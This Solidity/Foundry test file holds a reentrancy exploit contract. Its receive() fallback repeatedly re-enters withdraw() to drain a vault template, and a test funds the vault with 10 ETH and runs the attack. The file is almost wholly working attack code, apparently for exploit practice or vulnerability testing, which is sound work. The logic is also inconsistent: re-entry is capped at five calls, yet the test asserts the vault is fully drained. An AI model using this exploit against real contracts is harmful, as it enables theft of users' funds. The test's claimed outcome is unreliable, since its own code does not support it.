// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {console2} from "forge-std/console2.sol";
import {Test} from "forge-std/Test.sol";
import {ReentrancyVault} from "../templates/ReentrancyVault.sol";

/// @notice Exploit test: drain the vault via reentrancy
contract ReentrancyExploit {
    ReentrancyVault public vault;
    uint256 public timesEntered;

    constructor(address _vault) {
        vault = ReentrancyVault(_vault);
    }

    function deposit() external payable {
        require(msg.value > 0);
        vault.deposit{value: msg.value}();
    }

    /// @notice Fallback — re-enter withdraw while balance is still > 0
    receive() external payable {
        if (address(vault).balance >= 1 ether && timesEntered < 5) {
            timesEntered++;
            vault.withdraw();
        }
    }

    function attack() external {
        vault.withdraw();
    }
}

contract ReentrancyTest is Test {
    ReentrancyVault public vault;
    ReentrancyExploit public attacker;

    address constant USER = address(0x1);
    uint256 constant VAULT_FUNDING = 10 ether;

    function setUp() external {
        // Fund the vault
        vm.deal(USER, VAULT_FUNDING);
        vm.prank(USER);
        vault = new ReentrancyVault{value: VAULT_FUNDING}();
    }

    function test_reentrancy_drainsVault() external {
        // Deploy attacker funded with 1 ETH
        vm.deal(address(this), 1 ether);
        attacker = new ReentrancyExploit(address(vault));

        // Attacker deposits 1 ETH
        vm.deal(address(attacker), 1 ether);
        vm.prank(address(attacker));
        attacker.deposit{value: 1 ether}();

        uint256 attackerBalBefore = address(attacker).balance;

        // Attack: re-enter withdraw 5 times
        vm.prank(address(attacker));
        attacker.attack();

        uint256 attackerBalAfter = address(attacker).balance;

        console2.log("Attacker balance before:", attackerBalBefore);
        console2.log("Attacker balance after:", attackerBalAfter);
        console2.log("Vault balance:", address(vault).balance);

        // Attacker should have drained the vault (all 10 ETH)
        assertGt(attackerBalAfter, attackerBalBefore);
        assertEq(address(vault).balance, 0);
    }
}
